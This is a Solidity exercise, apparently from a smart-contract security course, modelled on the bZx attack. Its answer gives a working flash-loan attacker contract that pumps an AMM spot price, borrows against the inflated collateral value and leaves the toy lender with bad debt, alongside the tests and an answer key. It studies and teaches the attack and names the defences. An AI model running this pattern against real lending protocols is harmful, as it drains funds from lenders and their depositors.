# Problem 1306: Spot-Price Oracle Manipulation with a Flash Loan

- **Difficulty:** Hard
- **Topics:** AMM spot price as an oracle, flash loans, collateral valuation, undercollateralised borrowing, `approve` flows, Foundry exploit and fuzz tests
- **Source:** Original · [Uniswap v2: oracles](https://developers.uniswap.org/contracts/v2/concepts/core-concepts/oracles), [Chainlink: Data Feeds](https://docs.chain.link/data-feeds), [Quantstamp: facts about the bZx hacks](https://quantstamp.com/blog/10-quick-and-dirty-facts-about-the-bzx-hacks), [ERC-3156: Flash Loans](https://eips.ethereum.org/EIPS/eip-3156)

## Real-world context

**From job descriptions:** a security triager role at Nethermind covers triaging the findings of an AI audit tool and writing proofs of concept for them ([Nethermind: Web3 Security Triager (AuditAgent & AgentArena)](https://cryptojobslist.com/jobs/web3-security-triager-auditagent-at-nethermind)).

A price source that reads a pool's current reserves is one of the first things an automated scanner
flags, and one of the first that a human has to prove: a runnable proof of concept with the attacker's
exact profit settles whether the finding is real and how severe it is.

## Problem

In February 2020 the lending protocol bZx valued collateral with prices read from DEX markets. According
to Quantstamp's summary, an attacker pushed the sUSD price up in thin markets inside one atomic
transaction funded by a flash loan and left a position about 800,000 dollars underwater. The contracts
below are a small model of that pattern (all code and amounts are simplified):

- `SpotPool1306` (given) is a constant-product pool of `tkn` and `usd` (both 18 decimals) with a 0.3% fee on
  the input amount: `out = in * 997 * reserveOut / (reserveIn * 1000 + in * 997)`. Its
  `spotPrice() = reserveUsd * 1e18 / reserveTkn` is the current USD price of one TKN. It is seeded with
  1,000 TKN and 10,000 USD, so the price is 10 USD per TKN.
- `SpotLending1306` (given) lends USD against TKN collateral and values the collateral at
  `pool.spotPrice()` **at the moment of the call**: `limit = collateral * spotPrice / 1e18 * 7500 / 10_000`
  (75% loan-to-value). `maxBorrow(user)` is `limit - debt`, capped by the USD the lending contract
  holds. `borrow(amount)` reverts with `BorrowTooLarge(amount, maxBorrow)` above that.
- `FlashLender1306` (given) lends USD for one transaction. `flashLoan(receiver, amount)` sends `amount`,
  calls `receiver.onFlashLoan(amount, fee)` with `fee = amount * 9 / 10_000`, and reverts with
  `NotRepaid(expected, actual)` unless its balance grew by `fee` by the time the callback returns. The
  borrower repays by transferring `amount + fee` back inside the callback.

Write `OracleAttacker1306`. It implements `IFlashBorrower1306`. Before the attack the test mints
`collateralAmount` TKN to the attacker contract; it has no USD. The constructor (given) stores the
contracts and tokens.

- `attack(flashAmount, collateralAmount)` remembers `collateralAmount` and takes a flash loan of
  `flashAmount` USD.
- `onFlashLoan(amount, fee)` runs these steps **in this order**:
  1. approve the pool for USD and TKN and the lending contract for TKN (any amount that covers the steps);
  2. `bought = pool.swapUsdForTkn(amount)` (all the flash-loaned USD);
  3. store `pool.spotPrice()` in `priceAtBorrow`;
  4. `lending.depositCollateral(collateralAmount)`;
  5. store `lending.maxBorrow(address(this))` in `borrowed` and `lending.borrow(borrowed)`;
  6. `pool.swapTknForUsd(bought)` (sell everything bought in step 2);
  7. transfer `amount + fee` USD to the flash lender.

The attacker never repays the loan from the lending contract and keeps what is left of the USD.

## Examples

```text
pool 1,000 TKN / 10,000 USD (10 USD per TKN); lending holds 50,000 USD; flash lender holds 100,000 USD
the attacker holds 100 TKN (worth 1,000 USD, an honest limit of 750 USD)
attack(40_000 USD, 100 TKN):
  swap 40,000 USD -> 799.518... TKN; the spot price becomes 249.4 USD per TKN
  100 TKN are now worth 24,940 USD to the lender: borrow 75% = 18,705 USD
  swap the 799.518... TKN back -> 39,951.84... USD; the price returns to 10.048 USD per TKN
  repay 40,000 + 36 USD to the flash lender
  the attacker ends with 18,620.84... USD; its 100 TKN, now worth 1,004.8 USD, back a debt of 18,705 USD
attack(40_000 USD, 0): nothing to borrow against, the 40,036 USD cannot be repaid: the whole transaction
  reverts with ERC20InsufficientBalance (OpenZeppelin) and nothing moves
```

## Constraints

- Amounts in the tests stay below 2^96 wei. The tests give the attacker contract no ETH and no USD
  before the attack. The pool, the lender and the flash lender are never modified by the tests, other
  than by the attack.

## Hints

1. A pool's reserves are state: whoever can trade a large amount moves the price for the length of one
   transaction. Which contract reads that price, and when?
2. The collateral must be deposited, and the borrow must happen, while the price is pumped. The pump is
   undone afterwards by selling what was bought.
3. `ERC20.approve(spender, type(uint256).max)` is the usual one-line approval for all three spenders.

## Starter code

Write your code in [`solidity/src/practice/p1306_spot_price_oracle_manipulation.sol`](../solidity/src/practice/p1306_spot_price_oracle_manipulation.sol) (replace every `revert("Write your solution here");`, keep the tests unchanged), then run:

```bash
cd solidity
forge test --match-path src/practice/p1306_spot_price_oracle_manipulation.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {SafeERC20} from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import {IERC20Errors} from "@openzeppelin/contracts/interfaces/draft-IERC6093.sol";

interface IFlashBorrower1306 {
    function onFlashLoan(uint256 amount, uint256 fee) external;
}

/// Given: a mintable 18-decimals token used for both TKN and USD.
contract MockToken1306 is ERC20 {
    constructor(string memory name_, string memory symbol_) ERC20(name_, symbol_) {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

/// Given: a constant-product pool with a 0.3% input fee. Its `spotPrice` is the lender's oracle.
contract SpotPool1306 {
    using SafeERC20 for IERC20;

    error AlreadySeeded();

    IERC20 public immutable tkn;
    IERC20 public immutable usd;
    uint256 public reserveTkn;
    uint256 public reserveUsd;

    constructor(IERC20 tkn_, IERC20 usd_) {
        tkn = tkn_;
        usd = usd_;
    }

    function seed(uint256 tknAmount, uint256 usdAmount) external {
        if (reserveTkn != 0 || reserveUsd != 0) revert AlreadySeeded();
        reserveTkn = tknAmount;
        reserveUsd = usdAmount;
        tkn.safeTransferFrom(msg.sender, address(this), tknAmount);
        usd.safeTransferFrom(msg.sender, address(this), usdAmount);
    }

    /// USD (in wei) that one whole TKN (1e18 units) costs at the current reserves.
    function spotPrice() public view returns (uint256) {
        return reserveUsd * 1e18 / reserveTkn;
    }

    function swapUsdForTkn(uint256 usdIn) external returns (uint256 tknOut) {
        tknOut = _amountOut(usdIn, reserveUsd, reserveTkn);
        reserveUsd += usdIn;
        reserveTkn -= tknOut;
        usd.safeTransferFrom(msg.sender, address(this), usdIn);
        tkn.safeTransfer(msg.sender, tknOut);
    }

    function swapTknForUsd(uint256 tknIn) external returns (uint256 usdOut) {
        usdOut = _amountOut(tknIn, reserveTkn, reserveUsd);
        reserveTkn += tknIn;
        reserveUsd -= usdOut;
        tkn.safeTransferFrom(msg.sender, address(this), tknIn);
        usd.safeTransfer(msg.sender, usdOut);
    }

    function _amountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        uint256 inWithFee = amountIn * 997;
        return inWithFee * reserveOut / (reserveIn * 1000 + inWithFee);
    }
}

/// Given: lends USD against TKN valued at the pool's current spot price.
contract SpotLending1306 {
    using SafeERC20 for IERC20;

    error BorrowTooLarge(uint256 requested, uint256 available);

    uint256 public constant LTV_BPS = 7_500;

    SpotPool1306 public immutable pool;
    IERC20 public immutable tkn;
    IERC20 public immutable usd;
    mapping(address => uint256) public collateral;
    mapping(address => uint256) public debt;

    constructor(SpotPool1306 pool_, IERC20 tkn_, IERC20 usd_) {
        pool = pool_;
        tkn = tkn_;
        usd = usd_;
    }

    function depositCollateral(uint256 amount) external {
        collateral[msg.sender] += amount;
        tkn.safeTransferFrom(msg.sender, address(this), amount);
    }

    function collateralValue(address user) public view returns (uint256) {
        return collateral[user] * pool.spotPrice() / 1e18;
    }

    function maxBorrow(address user) public view returns (uint256) {
        uint256 limit = collateralValue(user) * LTV_BPS / 10_000;
        uint256 room = limit > debt[user] ? limit - debt[user] : 0;
        uint256 liquidity = usd.balanceOf(address(this));
        return room < liquidity ? room : liquidity;
    }

    function isHealthy(address user) external view returns (bool) {
        return debt[user] <= collateralValue(user) * LTV_BPS / 10_000;
    }

    function borrow(uint256 amount) external {
        uint256 available = maxBorrow(msg.sender);
        if (amount > available) revert BorrowTooLarge(amount, available);
        debt[msg.sender] += amount;
        usd.safeTransfer(msg.sender, amount);
    }
}

/// Given: lends USD for the length of one transaction, for a 0.09% fee.
contract FlashLender1306 {
    using SafeERC20 for IERC20;

    error NotRepaid(uint256 expected, uint256 actual);

    uint256 public constant FEE_BPS = 9;

    IERC20 public immutable usd;

    constructor(IERC20 usd_) {
        usd = usd_;
    }

    function flashLoan(IFlashBorrower1306 receiver, uint256 amount) external {
        uint256 fee = amount * FEE_BPS / 10_000;
        uint256 expected = usd.balanceOf(address(this)) + fee;
        usd.safeTransfer(address(receiver), amount);
        receiver.onFlashLoan(amount, fee);
        uint256 actual = usd.balanceOf(address(this));
        if (actual < expected) revert NotRepaid(expected, actual);
    }
}

/// Exploit: pump the pool price with the flash loan, borrow at the pumped price, undo the pump, repay.
contract OracleAttacker1306 is IFlashBorrower1306 {
    FlashLender1306 public immutable flash;
    SpotPool1306 public immutable pool;
    SpotLending1306 public immutable lending;
    IERC20 public immutable tkn;
    IERC20 public immutable usd;
    uint256 public priceAtBorrow;
    uint256 public borrowed;

    constructor(FlashLender1306 flash_, SpotPool1306 pool_, SpotLending1306 lending_, IERC20 tkn_, IERC20 usd_) {
        flash = flash_;
        pool = pool_;
        lending = lending_;
        tkn = tkn_;
        usd = usd_;
    }

    function attack(uint256 flashAmount, uint256 collateralAmount) external {
        revert("Write your solution here");
    }

    function onFlashLoan(uint256 amount, uint256 fee) external {
        revert("Write your solution here");
    }
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```solidity
contract SpotOracleTest1306 is Test {
    MockToken1306 internal tkn;
    MockToken1306 internal usd;
    SpotPool1306 internal pool;
    SpotLending1306 internal lending;
    FlashLender1306 internal flash;
    OracleAttacker1306 internal attacker;
    address internal bob = makeAddr("bob");

    function setUp() public {
        tkn = new MockToken1306("Token", "TKN");
        usd = new MockToken1306("Dollar", "USD");
        pool = new SpotPool1306(IERC20(address(tkn)), IERC20(address(usd)));
        lending = new SpotLending1306(pool, IERC20(address(tkn)), IERC20(address(usd)));
        flash = new FlashLender1306(IERC20(address(usd)));
        attacker = new OracleAttacker1306(flash, pool, lending, IERC20(address(tkn)), IERC20(address(usd)));

        tkn.mint(address(this), 1_000 ether);
        usd.mint(address(this), 10_000 ether);
        tkn.approve(address(pool), type(uint256).max);
        usd.approve(address(pool), type(uint256).max);
        pool.seed(1_000 ether, 10_000 ether);
        usd.mint(address(lending), 50_000 ether);
        usd.mint(address(flash), 100_000 ether);
    }

    function _attack(uint256 flashAmount, uint256 collateralAmount) internal {
        tkn.mint(address(attacker), collateralAmount);
        attacker.attack(flashAmount, collateralAmount);
    }

    function _amountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        uint256 inWithFee = amountIn * 997;
        return inWithFee * reserveOut / (reserveIn * 1000 + inWithFee);
    }

    function test_the_flash_loan_pumps_the_spot_price_and_the_attacker_borrows_against_it() public {
        assertEq(pool.spotPrice(), 10 ether);

        _attack(40_000 ether, 100 ether);

        assertEq(attacker.priceAtBorrow(), 249_399_999_999_999_999_999);
        assertEq(attacker.borrowed(), 18_704_999_999_999_999_999_925);
        assertEq(lending.debt(address(attacker)), 18_704_999_999_999_999_999_925);
        assertEq(lending.collateral(address(attacker)), 100 ether);
        // an honest 100 TKN position borrows at most 750 USD at the real price
        assertGt(attacker.borrowed(), 24 * 750 ether);
        assertEq(usd.balanceOf(address(lending)), 50_000 ether - attacker.borrowed());
    }

    function test_the_attacker_repays_the_flash_loan_and_keeps_the_rest() public {
        _attack(40_000 ether, 100 ether);

        assertEq(usd.balanceOf(address(attacker)), 18_620_841_184_428_730_017_128);
        assertEq(tkn.balanceOf(address(attacker)), 0);
        assertEq(usd.balanceOf(address(flash)), 100_036 ether);
    }

    function test_the_price_is_back_to_normal_and_the_lender_is_left_with_bad_debt() public {
        _attack(40_000 ether, 100 ether);

        assertEq(pool.reserveTkn(), 1_000 ether);
        assertEq(pool.reserveUsd(), 10_048_158_815_571_269_982_797);
        assertEq(pool.spotPrice(), 10_048_158_815_571_269_982);

        assertEq(lending.collateralValue(address(attacker)), 1_004_815_881_557_126_998_200);
        assertFalse(lending.isHealthy(address(attacker)));
        assertEq(lending.maxBorrow(address(attacker)), 0);
        assertEq(
            lending.debt(address(attacker)) - lending.collateralValue(address(attacker)), 17_700_184_118_442_873_001_725
        );

        // an honest user with the same collateral is limited to 753.61 USD at this price
        tkn.mint(bob, 100 ether);
        vm.startPrank(bob);
        tkn.approve(address(lending), 100 ether);
        lending.depositCollateral(100 ether);
        vm.expectRevert(
            abi.encodeWithSelector(
                SpotLending1306.BorrowTooLarge.selector, 753_611_911_167_845_248_651, 753_611_911_167_845_248_650
            )
        );
        lending.borrow(753_611_911_167_845_248_651);
        lending.borrow(753_611_911_167_845_248_650);
        vm.stopPrank();
    }

    function test_without_collateral_the_flash_loan_cannot_be_repaid_and_nothing_moves() public {
        vm.expectRevert(
            abi.encodeWithSelector(
                IERC20Errors.ERC20InsufficientBalance.selector,
                address(attacker),
                39_951_841_184_428_730_017_203,
                40_036 ether
            )
        );
        attacker.attack(40_000 ether, 0);

        assertEq(pool.reserveTkn(), 1_000 ether);
        assertEq(pool.reserveUsd(), 10_000 ether);
        assertEq(usd.balanceOf(address(flash)), 100_000 ether);
        assertEq(usd.balanceOf(address(attacker)), 0);
    }

    function testFuzz_the_attacker_profit_follows_the_pump_model(uint256 flashAmount, uint256 collateralAmount) public {
        flashAmount = bound(flashAmount, 10_000 ether, 60_000 ether);
        collateralAmount = bound(collateralAmount, 10 ether, 100 ether);

        // model: buy TKN with the flash loan, read the pumped price, sell the TKN back
        uint256 bought = _amountOut(flashAmount, 10_000 ether, 1_000 ether);
        uint256 reserveUsd = 10_000 ether + flashAmount;
        uint256 reserveTkn = 1_000 ether - bought;
        uint256 pumpedPrice = reserveUsd * 1e18 / reserveTkn;
        uint256 expectedBorrow = collateralAmount * pumpedPrice / 1e18 * 7_500 / 10_000;
        uint256 back = _amountOut(bought, reserveTkn, reserveUsd);
        uint256 fee = flashAmount * 9 / 10_000;

        _attack(flashAmount, collateralAmount);

        assertEq(attacker.priceAtBorrow(), pumpedPrice);
        assertEq(attacker.borrowed(), expectedBorrow);
        assertEq(usd.balanceOf(address(attacker)), expectedBorrow + back - flashAmount - fee);
        assertGt(usd.balanceOf(address(attacker)), 0);
        assertGt(lending.debt(address(attacker)), lending.collateralValue(address(attacker)));
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** the lender asks the pool "what is TKN worth right now?" and the answer depends on the pool's
reserves, which any trader can change for as long as they like, inside one transaction, with borrowed
money. A flash loan supplies the capital, a swap moves the price 25 times higher, the loan is taken at
that price, and a swap in the other direction restores almost all of it. The only costs are the swap
fees and the flash-loan fee (about 84 USD here); what the lender paid out, 18,705 USD against collateral
that is really worth about 1,005 USD, is the profit. Defences: a price that cannot be moved within one
transaction (a time-weighted average price over a long window, or a decentralised oracle such as
Chainlink), borrow caps and sanity checks against a second source.

**Solidity concepts:**

- An external call inside a callback runs in the same transaction, so state set earlier in the
  transaction is visible to it (here: the pool reserves).
- A flash loan is a call that must be repaid before it returns, checked with a balance comparison
  ([ERC-3156](https://eips.ethereum.org/EIPS/eip-3156)).
- Constant-product pricing: `reserveUsd / reserveTkn` changes with every swap
  ([Uniswap v2 oracles](https://developers.uniswap.org/contracts/v2/concepts/core-concepts/oracles)).
- `IERC20.approve` and `transfer` calls from a contract, and OpenZeppelin's `ERC20InsufficientBalance`
  custom error ([ERC-6093](https://eips.ethereum.org/EIPS/eip-6093)).

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {SafeERC20} from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import {IERC20Errors} from "@openzeppelin/contracts/interfaces/draft-IERC6093.sol";

interface IFlashBorrower1306 {
    function onFlashLoan(uint256 amount, uint256 fee) external;
}

/// Given: a mintable 18-decimals token used for both TKN and USD.
contract MockToken1306 is ERC20 {
    constructor(string memory name_, string memory symbol_) ERC20(name_, symbol_) {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

/// Given: a constant-product pool with a 0.3% input fee. Its `spotPrice` is the lender's oracle.
contract SpotPool1306 {
    using SafeERC20 for IERC20;

    error AlreadySeeded();

    IERC20 public immutable tkn;
    IERC20 public immutable usd;
    uint256 public reserveTkn;
    uint256 public reserveUsd;

    constructor(IERC20 tkn_, IERC20 usd_) {
        tkn = tkn_;
        usd = usd_;
    }

    function seed(uint256 tknAmount, uint256 usdAmount) external {
        if (reserveTkn != 0 || reserveUsd != 0) revert AlreadySeeded();
        reserveTkn = tknAmount;
        reserveUsd = usdAmount;
        tkn.safeTransferFrom(msg.sender, address(this), tknAmount);
        usd.safeTransferFrom(msg.sender, address(this), usdAmount);
    }

    /// USD (in wei) that one whole TKN (1e18 units) costs at the current reserves.
    function spotPrice() public view returns (uint256) {
        return reserveUsd * 1e18 / reserveTkn;
    }

    function swapUsdForTkn(uint256 usdIn) external returns (uint256 tknOut) {
        tknOut = _amountOut(usdIn, reserveUsd, reserveTkn);
        reserveUsd += usdIn;
        reserveTkn -= tknOut;
        usd.safeTransferFrom(msg.sender, address(this), usdIn);
        tkn.safeTransfer(msg.sender, tknOut);
    }

    function swapTknForUsd(uint256 tknIn) external returns (uint256 usdOut) {
        usdOut = _amountOut(tknIn, reserveTkn, reserveUsd);
        reserveTkn += tknIn;
        reserveUsd -= usdOut;
        tkn.safeTransferFrom(msg.sender, address(this), tknIn);
        usd.safeTransfer(msg.sender, usdOut);
    }

    function _amountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        uint256 inWithFee = amountIn * 997;
        return inWithFee * reserveOut / (reserveIn * 1000 + inWithFee);
    }
}

/// Given: lends USD against TKN valued at the pool's current spot price.
contract SpotLending1306 {
    using SafeERC20 for IERC20;

    error BorrowTooLarge(uint256 requested, uint256 available);

    uint256 public constant LTV_BPS = 7_500;

    SpotPool1306 public immutable pool;
    IERC20 public immutable tkn;
    IERC20 public immutable usd;
    mapping(address => uint256) public collateral;
    mapping(address => uint256) public debt;

    constructor(SpotPool1306 pool_, IERC20 tkn_, IERC20 usd_) {
        pool = pool_;
        tkn = tkn_;
        usd = usd_;
    }

    function depositCollateral(uint256 amount) external {
        collateral[msg.sender] += amount;
        tkn.safeTransferFrom(msg.sender, address(this), amount);
    }

    function collateralValue(address user) public view returns (uint256) {
        return collateral[user] * pool.spotPrice() / 1e18;
    }

    function maxBorrow(address user) public view returns (uint256) {
        uint256 limit = collateralValue(user) * LTV_BPS / 10_000;
        uint256 room = limit > debt[user] ? limit - debt[user] : 0;
        uint256 liquidity = usd.balanceOf(address(this));
        return room < liquidity ? room : liquidity;
    }

    function isHealthy(address user) external view returns (bool) {
        return debt[user] <= collateralValue(user) * LTV_BPS / 10_000;
    }

    function borrow(uint256 amount) external {
        uint256 available = maxBorrow(msg.sender);
        if (amount > available) revert BorrowTooLarge(amount, available);
        debt[msg.sender] += amount;
        usd.safeTransfer(msg.sender, amount);
    }
}

/// Given: lends USD for the length of one transaction, for a 0.09% fee.
contract FlashLender1306 {
    using SafeERC20 for IERC20;

    error NotRepaid(uint256 expected, uint256 actual);

    uint256 public constant FEE_BPS = 9;

    IERC20 public immutable usd;

    constructor(IERC20 usd_) {
        usd = usd_;
    }

    function flashLoan(IFlashBorrower1306 receiver, uint256 amount) external {
        uint256 fee = amount * FEE_BPS / 10_000;
        uint256 expected = usd.balanceOf(address(this)) + fee;
        usd.safeTransfer(address(receiver), amount);
        receiver.onFlashLoan(amount, fee);
        uint256 actual = usd.balanceOf(address(this));
        if (actual < expected) revert NotRepaid(expected, actual);
    }
}

/// Exploit: pump the pool price with the flash loan, borrow at the pumped price, undo the pump, repay.
contract OracleAttacker1306 is IFlashBorrower1306 {
    FlashLender1306 public immutable flash;
    SpotPool1306 public immutable pool;
    SpotLending1306 public immutable lending;
    IERC20 public immutable tkn;
    IERC20 public immutable usd;
    uint256 public priceAtBorrow;
    uint256 public borrowed;
    uint256 private _collateralAmount;

    constructor(FlashLender1306 flash_, SpotPool1306 pool_, SpotLending1306 lending_, IERC20 tkn_, IERC20 usd_) {
        flash = flash_;
        pool = pool_;
        lending = lending_;
        tkn = tkn_;
        usd = usd_;
    }

    function attack(uint256 flashAmount, uint256 collateralAmount) external {
        _collateralAmount = collateralAmount;
        flash.flashLoan(this, flashAmount);
    }

    function onFlashLoan(uint256 amount, uint256 fee) external {
        usd.approve(address(pool), type(uint256).max);
        tkn.approve(address(pool), type(uint256).max);
        tkn.approve(address(lending), type(uint256).max);

        uint256 bought = pool.swapUsdForTkn(amount);
        priceAtBorrow = pool.spotPrice();
        lending.depositCollateral(_collateralAmount);
        borrowed = lending.maxBorrow(address(this));
        lending.borrow(borrowed);
        pool.swapTknForUsd(bought);
        usd.transfer(address(flash), amount + fee);
    }
}
```

Full tested solution: [`solidity/src/solutions/p1306_spot_price_oracle_manipulation.sol`](../solidity/src/solutions/p1306_spot_price_oracle_manipulation.sol)

</details>
